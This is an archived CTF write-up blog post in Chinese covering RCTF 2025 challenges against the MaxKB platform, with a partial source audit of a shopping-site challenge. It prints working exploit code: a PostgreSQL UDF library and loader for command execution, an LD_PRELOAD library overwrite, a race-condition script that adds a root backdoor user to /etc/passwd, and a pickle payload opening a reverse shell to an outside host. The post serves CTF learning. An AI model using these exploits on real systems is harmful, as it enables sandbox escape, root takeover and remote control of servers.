---
title: RCTF 2025
author: C1oudfL0w0
blog_name: 雲流のLowest World
blog_url: https://c1oudfl0w0.github.io/blog/
source_url: https://c1oudfl0w0.github.io/blog/2025/11/15/RCTF-2025
published_at: '2025-11-15'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 参考： n1 的 wp： <https://wx.zsxq.com/group/824215518412> ROIS 官方的 wp： <https://github.com/team-rois/RCTF2025/blob/ba05089e81ae1950e27fa7d7ce24af6705a3716b/>
  SU 的 w...
license: 版权归原作者所有
content_hash: sha256:24edb63445a7161ce96a3b7160dc0a166df361dbd44f25627c0cc86e7b35ea57
---

> **原文标题**：RCTF 2025
> **作者 / 博客**：C1oudfL0w0（[雲流のLowest World](https://c1oudfl0w0.github.io/blog/)）
> **原文链接**：<https://c1oudfl0w0.github.io/blog/2025/11/15/RCTF-2025>
> **发布日期**：2025-11-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

参考：

n1 的 wp： <https://wx.zsxq.com/group/824215518412>

ROIS 官方的 wp： <https://github.com/team-rois/RCTF2025/blob/ba05089e81ae1950e27fa7d7ce24af6705a3716b/>

SU 的 wp： <https://su-team.cn/post/rctf-2025-su-wu/>

---

# RootKB（复现）

Try to root my [MaxKB](https://github.com/1Panel-dev/MaxKB/tree/v2).

```docker
FROM 1panel/maxkb:v2.3.1
COPY flag /root/flag
```

是最新版本，打开项目可以看到几个新出的 CVE：[CVE-2025-64511](https://github.com/1Panel-dev/MaxKB/security/advisories/GHSA-9287-g7px-9rp4)，[CVE-2025-64703](https://github.com/1Panel-dev/MaxKB/security/advisories/GHSA-qwvm-x4xh-g2qq)

生效版本是 2.3.0 及之前，对比一下两个版本的源码：<https://github.com/1Panel-dev/MaxKB/compare/v2.3.0...v2.3.1>

![](./images/01.webp)

关键字的过滤很好绕过，尝试直接执行命令

```python
import os,subprocess
def a():
    # return os.popen('env')
    b = subprocess
    return b.call('env')
```

会发现连 sh 都没权限用

先看看 sandbox 环境变量

```python
import os,subprocess
def a():
    # return os.popen('env')
    # b = subprocess
    # return b.call('env')
    return os.environ

# environ({'LD_PRELOAD': '/opt/maxkb-app/sandbox/sandbox.so', 'HOME': '/opt/maxkb-app/sandbox', 'SHELL': '/opt/py3/bin/python', 'USER': 'sandbox', 'LOGNAME': 'sandbox', 'MAIL': '/var/mail/sandbox', 'LC_CTYPE': 'C.UTF-8'})
```

## pgsql getshell（no root）

配置里面有数据库的密码，测试发现可以用 pgsql 来跳出沙盒，redis 没法修改 config

```python
import os,subprocess,socket,shutil,sys,gc,time,redis,psycopg2
def a():
    # r = redis.Redis('0.0.0.0',6379,password='Password123@redis')
    # return r.config_set('dir','/opt/maxkb-app/sandbox/execute')
    conn = psycopg2.connect(database="postgres", user="root", password="Password123@postgres", host="0.0.0.0", port="5432")
    cursor = conn.cursor()
    cursor.execute('select pg_read_file(\'/etc/passwd\');')
    rows = cursor.fetchall()
    return rows
```

![](./images/02.webp)

```sql
select version();
-- PostgreSQL 17.6 (Debian 17.6-2.pgdg13+1) on aarch64-unknown-linux-gnu, compiled by gcc (Debian 14.2.0-19) 14.2.0, 64-bit
select * from pg_language;
-- internal, c, sql, plpgsql
```

尝试本地编译 pg17 的 udf.so 进行提权，参考 <https://r0fus0d.blog.ffffffff0x.com/post/postgresql-pentest/#cve-2019-9193-postgresql-%E9%AB%98%E6%9D%83%E9%99%90%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E>

evil.c： <https://github.com/Ape1ron/davinci/blob/29eec71780150adfa50e0e7751ba1782acfeed2f/lib/postgresql/eval_16.c>

```c
/*
	lib_postgresqludf_sys - a library with miscellaneous (operating) system level functions
	Copyright (C) 2009-2010  Bernardo Damele A. G.
	web: http://bernardodamele.blogspot.com/
	email: bernardo.damele@gmail.com

	This library is free software; you can redistribute it and/or
	modify it under the terms of the GNU Lesser General Public
	License as published by the Free Software Foundation; either
	version 2.1 of the License, or (at your option) any later version.

	This library is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the GNU
	Lesser General Public License for more details.

	You should have received a copy of the GNU Lesser General Public
	License along with this library; if not, write to the Free Software
	Foundation, Inc., 51 Franklin Street, Fifth Floor, Boston, MA  02110-1301  USA
*/

#if defined(_WIN32) || defined(_WIN64) || defined(__WIN32__) || defined(WIN32)
#define _USE_32BIT_TIME_T
#define DLLEXP __declspec(dllexport)
#define BUILDING_DLL 1
#else
#define DLLEXP
#include <sys/mman.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#endif

#include <postgres.h>
#include <fmgr.h>
#include <stdlib.h>
#include <string.h>

#include <ctype.h>

#if defined(_WIN32) || defined(_WIN64) || defined(__WIN32__) || defined(WIN32)
DWORD WINAPI exec_payload(LPVOID lpParameter);
#endif

#ifdef PG_MODULE_MAGIC
PG_MODULE_MAGIC;
#endif

char *text_ptr_to_char_ptr(text *arg)
{
	char *retVal;
	int arg_size = VARSIZE(arg) - VARHDRSZ;
	retVal = (char *)malloc(arg_size + 1);

	memcpy(retVal, VARDATA(arg), arg_size);
	retVal[arg_size] = '\0';

	return retVal;
}

text *chr_ptr_to_text_ptr(char *arg)
{
	text *retVal;

	retVal = (text *)malloc(VARHDRSZ + strlen(arg));
#ifdef SET_VARSIZE
	SET_VARSIZE(retVal, VARHDRSZ + strlen(arg));
#else
	VARATT_SIZEP(retVal) = strlen(arg) + VARHDRSZ;
#endif
	memcpy(VARDATA(retVal), arg, strlen(arg));

	return retVal;
}

PG_FUNCTION_INFO_V1(sys_exec);
#ifdef PGDLLIMPORT
extern PGDLLIMPORT Datum sys_exec(PG_FUNCTION_ARGS) {
#else
extern DLLIMPORT Datum sys_exec(PG_FUNCTION_ARGS) {
#endif
	text *argv0 = PG_GETARG_TEXT_P(0);
	int32 result = 0;
	char *command;

	command = text_ptr_to_char_ptr(argv0);

	/*
	Only if you want to log
	elog(NOTICE, "Command execution: %s", command);
	*/

	result = system(command);
	free(command);

	PG_FREE_IF_COPY(argv0, 0);
	PG_RETURN_INT32(result);
}

PG_FUNCTION_INFO_V1(sys_eva);
#ifdef PGDLLIMPORT
extern PGDLLIMPORT Datum sys_eva(PG_FUNCTION_ARGS) {
#else
extern DLLIMPORT Datum sys_eva(PG_FUNCTION_ARGS) {
#endif
	text *argv0 = PG_GETARG_TEXT_P(0);
	text *result_text;
	char *command;
	char *result;
	FILE *pipe;
	char *line;
	int32 outlen, linelen;

	command = text_ptr_to_char_ptr(argv0);

	/*
	Only if you want to log
	elog(NOTICE, "Command evaluated: %s", command);
	*/

	line = (char *)malloc(1024);
	result = (char *)malloc(1);
	outlen = 0;

    result[0] = (char)0;

	pipe = popen(command, "r");

	while (fgets(line, sizeof(line), pipe) != NULL) {
		linelen = strlen(line);
		result = (char *)realloc(result, outlen + linelen);
		strncpy(result + outlen, line, linelen);
		outlen = outlen + linelen;
	}

	pclose(pipe);

	if (*result) {
		result[outlen-1] = 0x00;
	}

	result_text = chr_ptr_to_text_ptr(result);

	PG_RETURN_POINTER(result_text);
}

PG_FUNCTION_INFO_V1(sys_fileread);
#ifdef PGDLLIMPORT
extern PGDLLIMPORT Datum sys_fileread(PG_FUNCTION_ARGS) {
#else
extern DLLIMPORT Datum sys_fileread(PG_FUNCTION_ARGS) {
#endif
	text *argv0 = PG_GETARG_TEXT_P(0);
	text *result_text;
	int32 len;
	int32 i, j;
	char *filename;
	char *result;
	char *buffer;
	char table[] = "0123456789ABCDEF";
	FILE *file;

	filename = text_ptr_to_char_ptr(argv0);

	file = fopen(filename, "rb");
	if (!file)
	{
		PG_RETURN_NULL();
	}
	fseek(file, 0, SEEK_END);
	len = ftell(file);
	fseek(file, 0, SEEK_SET);

	buffer=(char *)malloc(len + 1);
	if (!buffer)
	{
		fclose(file);
		PG_RETURN_NULL();
	}

	fread(buffer, len, 1, file);
	fclose(file);

	result = (char *)malloc(2*len + 1);
	for (i=0, j=0; i<len; i++)
	{
		result[j++] = table[(buffer[i] >> 4) & 0x0f];
		result[j++] = table[ buffer[i]	   & 0x0f];
	}
	result[j] = '\0';

	result_text = chr_ptr_to_text_ptr(result);

	free(result);
	free(buffer);
	free(filename);

	PG_RETURN_POINTER(result_text);
}
```

exp：

```python
#~/usr/bin/env python 2.7
#-*- coding:utf-8 -*-
import sys

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print "Usage:python " + sys.argv[0] + "inputfile"
        sys.exit()
    fileobj = open(sys.argv[1],'rb')
    i = 0
    j = 1
    sys.stdout.write("SELECT lo_create(9023);insert into pg_largeobject values (9023, 0, decode('")
    for b in fileobj.read():
        sys.stdout.write(r'{:02x}'.format(ord(b)))
        i = i + 1
        if i % 2048 == 0:
            sys.stdout.write("','hex'));insert into pg_largeobject values (9023,"+str(j)+", decode('")
            j = j + 1
    fileobj.close()
    sys.stdout.write("','hex'));SELECT lo_export(9023, 'shell.so');")
```

打入上面的 payload 后载入 so

```sql
CREATE OR REPLACE FUNCTION sys_eva(text) RETURNS text AS '/opt/maxkb/data/postgresql/pgdata/shell.so', 'sys_eva' LANGUAGE C STRICT;select sys_eva('id');
```

于是实现沙盒逃逸

![](./images/03.webp)

但是还得提到 root，没招了

---

## LD_PRELOAD

考虑到后面放出了 RootKB– 反而解的更少，猜测应该是在 2.3.1 加的新东西发力了，观察 commit 变化

![](./images/04.webp)

从 docker 里查看进程我们可以发现这个服务是用 root 权限起的，如果我们能劫持这里的 LD_PRELOAD 就能拿下，查看权限（唉基础不扎实以为 sandbox 这里是 rx 权限）

```bash
-rwxr-xr-x 1 sandbox root  70K Nov 13 11:19 sandbox.so
```

sandbox 有 rwx 权限，那就是可写，那直接写恶意 so 就完事了

sandbox.c

```c
#include <stdio.h>
__attribute__((constructor)) void abc(void) {
const char *src = "/root/flag";
const char *dst = "/opt/maxkb-app/apps/static/admin/assets/flag";
rename(src, dst);
}
```

b64 写进去即可

```python
import base64
import os
def a():
    with open("/opt/maxkb-app/sandbox/sandbox.so", "wb") as f:
        f.write(base64.b64decode(""))
    os.popen("whoami")
    return "success"
```

然后访问静态目录读取

![](./images/05.webp)

---

# RootKB–（复现）

版本降到了 2.3.0，没有 LD_PRELOAD 了

## 解法一：条件竞争 chown

尝试写一个 sleep 延迟删除在 docker 里看看 execute 目录下沙盒执行的脚本内容

```python
try:
    import os
    import sys
    import json
    path_to_exclude = ['/opt/py3/lib/python3.11/site-packages', '/opt/maxkb-app/apps']
    sys.path = [p for p in sys.path if p not in path_to_exclude]
    sys.path += ['/opt/py3/lib/python3.11/site-packages', '/opt/maxkb-app/sandbox/python-packages', '/opt/maxkb/python-packages']
    locals_v={}
    keywords={}
    globals_v={}
    exec('import time\ndef a():\n    return time.sleep(20)', globals_v, locals_v)
    f_name, f = locals_v.popitem()
    for local in locals_v:
        globals_v[local] = locals_v[local]
    exec_result=f(**keywords)
    with open('/opt/maxkb-app/sandbox/result/019a9ba8-e320-7b83-92c4-8787494f094f.result', 'w') as file:
        file.write(json.dumps({"code":200,"msg":"成功","data":exec_result}, default=str))
except Exception as e:
    with open('/opt/maxkb-app/sandbox/result/019a9ba8-e320-7b83-92c4-8787494f094f.result', 'w') as file:
        file.write(json.dumps({"code":500,"msg":str(e),"data":None}))
```

在 2.3.0 的源码中

```python
def _exec_sandbox(self, _code, _id):
    exec_python_file = f'{self.sandbox_path}/execute/{_id}.py'
    with open(exec_python_file, 'w') as file:
        file.write(_code)
        os.system(f"chown {self.user}:root {exec_python_file}")
    kwargs = {'cwd': BASE_DIR}
    subprocess_result = subprocess.run(
        ['su', '-s', python_directory, '-c', "exec(open('" + exec_python_file + "').read())", self.user],
        text=True,
        capture_output=True, **kwargs)
    os.remove(exec_python_file)
    return subprocess_result
```

存在对写入的 py 文件进行 chown 的操作，但是这里有个问题，`chown` 默认会跟随 symlink 并修改其目标文件，这一点可以想到 [2024 年巅峰极客的 php_online](/blog/2024/08/17/%E5%B7%85%E5%B3%B0%E6%9E%81%E5%AE%A22024/#php-online%EF%BC%88%E5%A4%8D%E7%8E%B0%EF%BC%89)

如果我们能让这里的 exec_python_file 为一个 symlink，就可以使用 chown 操纵系统中任意文件的所有权

那么这里最大的问题就是如何得知 _id 的值，这里是 `_id = str(uuid.uuid7())`

…

ai 太可怕了，直接把 exp 吐出来了：

```python
import requests
import threading
import time
import sys
import json

# ================= 配置区域 =================
# MaxKB 目标地址
TARGET_URL = "http://127.0.0.1:28080"
# 需要一个具有「应用调试」或「工具测试」权限的账号
USERNAME = "admin"
PASSWORD = "MaxKB@123456"

# ================= 恶意 Payload (注入到 MaxKB 内部运行) =================
# 注意：根据源码，sandbox 路径默认为 /opt/maxkb-app/sandbox
# 执行目录为 /opt/maxkb-app/sandbox/execute
INTERNAL_RACER_CODE = r"""
import os
import time
import threading
import glob

# 攻击目标：系统密码文件
TARGET_FILE = '/etc/passwd'
# 监听目录：源码中硬编码的路径
SANDBOX_EXEC_DIR = '/opt/maxkb-app/sandbox/execute'

# 提权后写入的后门用户 (user: toor, pass: root)
BACKDOOR_ENTRY = 'toor:$1$u1UR7D3z$Zp7IvFndtV5XH/tYozXi6.:0:0:root:/root:/bin/bash\n'

def racer():
    print(f"[Internal] Monitoring {SANDBOX_EXEC_DIR} for race condition...")
    while True:
        try:
            # 极速扫描目录下的 .py 文件
            # 源码使用 uuid.uuid7() 生成文件名，无法预测，只能根据扩展名扫描
            files = [f for f in os.listdir(SANDBOX_EXEC_DIR) if f.endswith('.py')]

            for filename in files:
                filepath = os.path.join(SANDBOX_EXEC_DIR, filename)

                # 排除软链接本身，防止死循环
                if not os.path.islink(filepath):
                    try:
                        # === 竞争核心 ===
                        # 1. 发现新生成的 py 文件
                        # 2. 瞬间删除
                        os.remove(filepath)
                        # 3. 建立指向 /etc/passwd 的软链接
                        os.symlink(TARGET_FILE, filepath)
                        print(f"[Internal] Swapped {filename} -> {TARGET_FILE}")
                    except OSError:
                        # 文件可能已经被主进程锁住或删除，忽略错误继续尝试
                        pass
        except Exception as e:
            pass

def privilege_escalation():
    print("[Internal] Watching /etc/passwd permissions...")
    start_t = time.time()
    # 监控 30 秒
    while time.time() - start_t < 30:
        try:
            # 检查是否获得了写权限
            if os.access(TARGET_FILE, os.W_OK):
                print("[Internal] SUCCESS! /etc/passwd is writable!")

                # 写入后门
                with open(TARGET_FILE, 'r') as f:
                    content = f.read()

                if "toor" not in content:
                    with open(TARGET_FILE, 'a') as f:
                        f.write(BACKDOOR_ENTRY)
                    print("[Internal] Backdoor user 'toor' injected.")

                # 验证 root 权限
                print("[Internal] Root access confirmed.")
                return
        except:
            pass
        time.sleep(0.1)

def main():
    # 启动竞争线程
    t = threading.Thread(target=racer)
    t.daemon = True
    t.start()

    # 启动提权监控
    privilege_escalation()
    return "test"
"""

# ================= 控制器 (运行在攻击者本地) =================
class MaxKBExploit:
    def __init__(self, url, user, pwd):
        self.url = url.rstrip('/')
        self.username = user
        self.password = pwd
        self.headers = {}

    def login(self):
        print(f"[*] Logging in as {self.username}...")
        try:
            res = requests.post(f"{self.url}/admin/api/user/login", json={
                "username": self.username, "encryptedData": "ftKwsap5K0YkhVj5uELjL3AUkPTU19rG3AyI9S16coqMQuc5f1dPj3oCDuAYhR4VRPzcL0hFF40DLTw/tAXfyvmf/0GEsYLkCtz0E5waThE6fooF5zC2vlGliEqVnrv991QULxtIiNLY7xKlg+R4rUa5u4Z1NNDC0/hUvNRO+i9fGjtCM2Xpc6VgQzwBB4h0G4nb1snRQCAPzu/4DKAx0yU7Bbg9dbZVxXsVssnxipneZ4hj1jiE8HTn/7ZUEu2kj6QvzMe2AltP6gwF4e0YZcNEMeF7ig2uwFee4p6aWQBs3CZ1+YFATRwXksxYmvCqz68sJLcnKmraXS3v85BflA=="
            })
            if res.status_code == 200 and "data" in res.json():
                token = res.json()['data']['token']
                self.headers = {"Authorization": f"Bearer {token}"}
                print("[+] Login successful.")
                return True
        except Exception as e:
            print(f"[-] Login failed: {e}")
        return False

    def trigger_debug(self, code, wait=True):
        """
        利用 MaxKB 的工具调试接口执行 Python 代码。
        根据源码，这里触发 ToolExecutor.exec_code
        """
        # 实战中 endpoint 可能不同，通常是 /api/application/{id}/chat 或 /api/tool/debug
        # 这里假设直接调用工具单元测试接口
        endpoint = f"{self.url}/admin/api/workspace/default/tool/debug" # 需要根据实际抓包调整

        payload = {
            "code": code,
            "debug_field_list":[],
            "input_field_list":[],
            "init_field_list":[],
            "init_params":{}
        }

        try:
            if wait:
                # 这里的 timeout 设置较长，等待 Racer 跑完
                res = requests.post(endpoint, json=payload, headers=self.headers, timeout=35, proxies={"http": "127.0.0.1:8083"})
                return res.text
            else:
                # 触发但不等待，只为了制造文件写入
                requests.post(endpoint, json=payload, headers=self.headers, timeout=0.5)
        except requests.exceptions.ReadTimeout:
            pass
        except Exception as e:
            # print(e)
            pass

    def run(self):
        if not self.login():
            return

        print("[*] Phase 1: Injecting Racer payload...")
        # 启动一个线程来保持 Racer 在服务端运行
        racer_thread = threading.Thread(
            target=self.trigger_debug,
            args=(INTERNAL_RACER_CODE, True)
        )
        racer_thread.start()

        # 给 Racer 一点启动时间
        time.sleep(2)

        print("[*] Phase 2: Flooding triggers to spark Race Condition...")
        # 并发发送 50 个请求，增加命中概率
        for i in range(50):
            sys.stdout.write(f"\r[>] Sending trigger {i+1}/50...")
            sys.stdout.flush()
            # 发送极短的代码，只为触发 _exec_sandbox 中的 open 和 chown
            dummy_code = f"print('Race_Attempt_{i}')"
            threading.Thread(
                target=self.trigger_debug,
                args=(dummy_code, False)
            ).start()
            # 极其短暂的延迟，避免网络阻塞，同时保持高并发
            time.sleep(0.05)

        print("\n[*] Waiting for racer to complete...")
        racer_thread.join()
        print("[*] Exploit finished. Check logs above for success.")
        print("[*] If successful, you can now su to 'toor' with password 'root'.")

if __name__ == "__main__":
    exp = MaxKBExploit(TARGET_URL, USERNAME, PASSWORD)
    exp.run()
```

然后就写入 /etc/passwd 了，接下来可以利用 pty 进行 su 提权操作

```bash
python3 -c "import pty, os; p = pty;p.spawn(['su', 'toor','-c', 'whoami'], lambda fd: (os.write(fd, b'123456\n') if b'ssword' in (d:=os.read(fd, 1024)) else 0, d)[1])"
```

这里就继续用上面拿到的 pgsql 的 shell 来命令执行

payload：

```python
import os,subprocess,socket,shutil,sys,gc,time,redis,psycopg2
def a():
    conn = psycopg2.connect(database="postgres", user="root", password="Password123@postgres", host="0.0.0.0", port="5432")
    cursor = conn.cursor()
    cursor.execute("CREATE OR REPLACE FUNCTION sys_eva(text) RETURNS text AS '/opt/maxkb/data/postgresql/pgdata/shell.so', 'sys_eva' LANGUAGE C STRICT;select sys_eva('python3 -c \"import pty, os; p=pty;p.spawn([\\\"su\\\", \\\"toor\\\",\\\"-c\\\", \\\"whoami\\\"], lambda fd: (os.write(fd, b\\\"superman\\n\\\") if b\\\"ssword\\\" in (d:=os.read(fd, 1024)) else 0, d)[1])\"');")
    rows = cursor.fetchall()
    return rows
```

![](./images/06.webp)

---

## 解法二：redis 打 pickle

拿到 py 项目之后喜闻乐见的找 pickle 环节

注意到 CELERY 使用了 pickle

```python
CELERY_task_serializer = 'pickle'
CELERY_result_serializer = 'pickle'
CELERY_accept_content = ['json', 'pickle']
```

看一下 Celery 是啥： <https://www.cnblogs.com/cwp-bg/p/8759638.html>

Celery 内部实现了 loads 进行反序列化，这个东西绕过了 RestrictedUnpickler

并且此处的 broker 是 redis 服务，即 pickle 是与 redis 进行的通信

```python
CELERY_BROKER_URL = ';'.join([CELERY_BROKER_URL_FORMAT % {
    'protocol': 'sentinel', 'password': CONFIG.get('REDIS_PASSWORD'),
    'host': item[0], 'port': item[1], 'db': redis_celery_db
} for item in sentinels])
```

redis 的密码是默认的 Password123@redis ，那么我们就可以通过与 redis 的交互打 Celery 的 pickle 反序列化

vulhub 上有一个 celery3 未授权打 pickle 的 exp： <https://github.com/vulhub/vulhub/blob/master/celery/celery3_redis_unauth/exploit.py>

题目版本是 celery 5.5.3

SU 的 exp：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MaxKB RCE Exploit - Complete Attack Chain
增加：远程写文件功能 write_remote_file()
增加：Redis Pickle 注入功能 inject_pickle_payload()
修正：修复了所有 'return' outside function 的语法错误
"""

import requests
import json
import sys
import os
import base64
import textwrap
import pickle
import subprocess
# Target configuration
TARGET_URL = "http://127.0.0.1:28080"
USERNAME = "admin"
PASSWORD = "MaxKB@123.."

# API endpoints
API_BASE = f"{TARGET_URL}/admin/api"
TOOL_DEBUG_API = f"{API_BASE}/workspace/default/tool/debug"

# Session setup
session = requests.session()
session.headers.update({
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Content-Type': 'application/json',
    'Accept': 'application/json'
})

def login():
    """
    Login to MaxKB and get JWT token.
    Returns the token string on success, None on failure.
    """
    login_data = {
        "username": USERNAME,
        "encryptedData": "VQLS7jsDK8kKlSccMNTZkXc1+CK2NzISGlSr7p8RMkAN5lJXcFoou9KrOl5luQoN7qQ+RRmt9nW4pBFLUobyD0EC8ZlyHWJSxDONebYZUg4/ycb/0L1H0l3D5KttE1hdekUUFSA3TCNyTKpdykGxau8VzSd7JLNm04lJc+pmQ64aI9dj7AN5OpbYNvHJlVWUNl7v1fGK4ty1goAlpaxm9g05uxTCx+pSyQz1cayZ21o6qP/hsLVI9vTpKyVsp3qVKD6p4m/vk0XWgxfX1D94dzyJGrpjKLxiSypnG66zgwqBDroqMIVSa2X43og3qcxr43k380kT/loCAQVBz0qRbA==",
    }
    login_api = f"{API_BASE}/user/login"

    try:
        resp = session.post(login_api, json=login_data)
        print(resp.text)
        if resp.status_code == 200:
            result = resp.json()
            if 'data' in result and result['data'] and 'token' in result['data']:
                token = result['data']['token']
                session.headers['AUTHORIZATION'] = f'Bearer {token}'
                print(f"[+] Login successful!")
                print(f"[+] JWT Token: {token[:50]}...")
                return token
            else:
                print(f"[-] Login failed: {result}")
                return None
        else:
            print(f"[-] Login request failed: {resp.status_code}")
            return None
    except Exception as e:
        print(f"[-] Login error: {e}")
        return None

def execute_python_code(code):
    """Execute Python code through tool debug endpoint"""
    payload = {
        "code": code,
        "input_field_list": [],
        "init_field_list": [],
        "init_params": {},
        "debug_field_list": []
    }

    try:
        resp = session.post(TOOL_DEBUG_API, json=payload)
        if resp.status_code == 200:
            result = resp.json()
            # print(result) # Uncomment for deep debugging
            if result.get('code') != 200:
                print(f"[-] Server-side error: {result.get('message')}")
            return result.get('data', 'No data returned')
        else:
            return f"HTTP {resp.status_code}: {resp.text}"
    except Exception as e:
        return f"Exception: {e}"

# ======================================
# ========= 新增：Pickle注入功能 =========
# ======================================
class PickleRCE:
    def __init__(self, command):
        self.command = command

    def __reduce__(self):
        # 返回一个可调用对象和其参数
        return (subprocess.call, (["python3","-c",'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.65.254",9999));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'],))

def inject_pickle_payload(redis_host, redis_port, redis_password, token, command):
    """
    Generates a pickle payload and injects it into Redis via the RCE vulnerability.
    """
    print(f"[*] Crafting pickle payload to execute command: '{command}'")

    pickle_payload = pickle.dumps(PickleRCE(command))
    b64_payload = base64.b64encode(pickle_payload).decode('ascii')
    redis_key = f":TOKEN:{token}"
    print(f"[*] Target Redis key will be: {redis_key}")

    remote_code = f"""
def set_pickle_in_redis():
    import redis
    import base64

    try:
        r = redis.Redis(host={redis_host!r}, port={redis_port}, password={redis_password!r}, db=0)
        redis_key = {redis_key!r}
        b64_payload = {b64_payload!r}
        pickle_data = base64.b64decode(b64_payload)
        r.set(redis_key, pickle_data)
        return f"OK: Successfully wrote {{len(pickle_data)}} bytes of pickle data to key '{{redis_key}}'."
    except Exception as e:
        return f"Redis Error: {{e}}"

set_pickle_in_redis() # <-- FIX: Removed 'return' from here
"""
    print("[*] Sending payload to remote server to inject into Redis...")
    return execute_python_code(remote_code)

def execute_system_command(cmd):
    """Execute system command using a robust method."""
    # Using subprocess is generally better than os.system for capturing output
    code = f"""
def run_cmd():
    import subprocess
    import shlex

    command = {cmd!r}
    try:
        # Use shlex.split for better argument handling
        args = shlex.split(command)
        result = subprocess.run(args, capture_output=True, text=True, timeout=10)

        output = result.stdout if result.stdout else ""
        error = result.stderr if result.stderr else ""

        if output or error:
            return f"STDOUT:\\n{{output}}\\nSTDERR:\\n{{error}}"
        else:
            return "Command executed with no output."

    except FileNotFoundError:
        return f"Error: Command not found or path does not exist."
    except Exception as e:
        return f"Command execution failed: {{e}}"

run_cmd() # <-- FIX: Removed 'return' from here
"""
    return execute_python_code(code)

def main():
    """Main exploitation function"""
    print("=" * 60)
    print("MaxKB RCE Exploit - Complete Attack Chain")
    print("=" * 60)
    print(f"[+] Target: {TARGET_URL}")

    # Step 1: Login
    print("\n[+] Step 1: Authentication")
    token = login()
    if not token:
        print("[-] Exploit failed - cannot login")
        return

    # Optional Step: Test basic code execution
    print("\n[*] Testing basic code execution...")
    test_code = """
def test():
    return "RCE confirmed - Code execution successful!"
test()
""" # <-- FIX: Removed 'return' from here too
    result = execute_python_code(test_code)
    print(f"[Result] {result}")
    if "RCE confirmed" not in str(result):
        print("[-] Basic RCE test failed. Aborting.")
        return

    # ==========================================================
    # ========= 核心利用步骤：注入Pickle Payload到Redis =========
    # ==========================================================
    print("\n[+] Step 2: Injecting Pickle Payload into Redis for RCE")

    # Configure Redis connection info
    redis_host = "127.0.0.1"
    redis_port = 6379
    redis_password = "Password123@redis"

    # Define the command you want to execute on the target server
    # command_to_execute = "bash -c 'bash -i >& /dev/tcp/YOUR_ATTACKER_IP/YOUR_PORT 0>&1'"
    # Or for a simple test:
    command_to_execute = "touch /tmp/pwned_by_pickle"

    # Call the injection function
    result = inject_pickle_payload(redis_host, redis_port, redis_password, token, command_to_execute)
    print(f"[Injection Result] {result}")

    if "OK:" in str(result):
        print("\n[+] Pickle payload injected successfully!")
        print("[*] The next time the application deserializes this token from Redis,")
        print(f"[*] the command '{command_to_execute}' should be executed on the server.")
        print("[*] You may need to trigger this by making another authenticated request or simply waiting.")
        print("[*] If using a reverse shell, make sure your listener (e.g., 'nc -lvnp YOUR_PORT') is running.")
    else:
        print("\n[-] Failed to inject pickle payload.")

    print("\n[+] You can now try to verify if the command was executed (if you used a non-interactive command).")
    print("[*] For example, checking if the file '/tmp/pwned_by_pickle' exists:")

    verification_result = execute_system_command("ls -l /tmp/pwned_by_pickle")
    print(f"[Verification Result]\n{verification_result}")

    print("\n" + "=" * 60)
    print("[+] EXPLOIT FINISHED")
    print("=" * 60)

if __name__ == "__main__":
    main()
```

## 解法三：SSRF to RCE

---

# UltimateFreeloader（复现）

审计源码

```java
package com.rois.happy_shopping.controller;

import com.rois.happy_shopping.common.Result;
import com.rois.happy_shopping.entity.Coupon;
import com.rois.happy_shopping.entity.Order;
import com.rois.happy_shopping.entity.Product;
import com.rois.happy_shopping.entity.User;
import com.rois.happy_shopping.service.CouponService;
import com.rois.happy_shopping.service.OrderService;
import com.rois.happy_shopping.service.ProductService;
import com.rois.happy_shopping.service.UserService;
import com.rois.happy_shopping.util.JwtUtil;
import java.math.BigDecimal;
import java.util.List;
import java.util.Set;
import java.util.stream.Collectors;
import javax.servlet.http.HttpServletRequest;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.CrossOrigin;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

@RestController
@RequestMapping({"/api/flag"})
@CrossOrigin(
    origins = {"*"}
)
public class FlagController {
    @Autowired
    private UserService userService;
    @Autowired
    private OrderService orderService;
    @Autowired
    private ProductService productService;
    @Autowired
    private CouponService couponService;
    @Autowired
    private JwtUtil jwtUtil;

    @GetMapping({"/get"})
    public Result<?> getFlag(HttpServletRequest request) {
        String token = this.getTokenFromRequest(request);
        if (token != null && this.jwtUtil.validateToken(token)) {
            String userId = this.jwtUtil.getUserIdFromToken(token);
            User user = this.userService.findById(userId);
            if (user == null) {
                return Result.error("account doesn't exist");
            } else {
                List<Order> userOrders = this.orderService.getUserOrders(userId);
                Set<String> purchasedProductIds = (Set)userOrders.stream().filter((order) -> "COMPLETED".equals(order.getStatus())).map(Order::getProductId).collect(Collectors.toSet());
                List<Product> allProducts = this.productService.getAllProducts();
                String xiaotudouId = null;
                String diguaId = null;
                String yuId = null;
                String datudouId = null;

                for(Product product : allProducts) {
                    if ("Little Potato".equals(product.getName())) {
                        xiaotudouId = product.getId();
                    } else if ("Sweet Potato".equals(product.getName())) {
                        diguaId = product.getId();
                    } else if ("Fish Fish".equals(product.getName())) {
                        yuId = product.getId();
                    } else if ("Large Potato".equals(product.getName())) {
                        datudouId = product.getId();
                    }
                }

                if (xiaotudouId != null && diguaId != null && yuId != null && datudouId != null) {
                    if (!purchasedProductIds.contains(xiaotudouId)) {
                        return Result.error("little potato needed~");
                    } else if (!purchasedProductIds.contains(diguaId)) {
                        return Result.error("sweet potato needed~");
                    } else if (!purchasedProductIds.contains(yuId)) {
                        return Result.error("fish needed~");
                    } else if (!purchasedProductIds.contains(datudouId)) {
                        return Result.error("large potato needed~");
                    } else if (user.getBalance().compareTo(new BigDecimal("10.00")) != 0) {
                        return Result.error("your balance is lower than 10~");
                    } else {
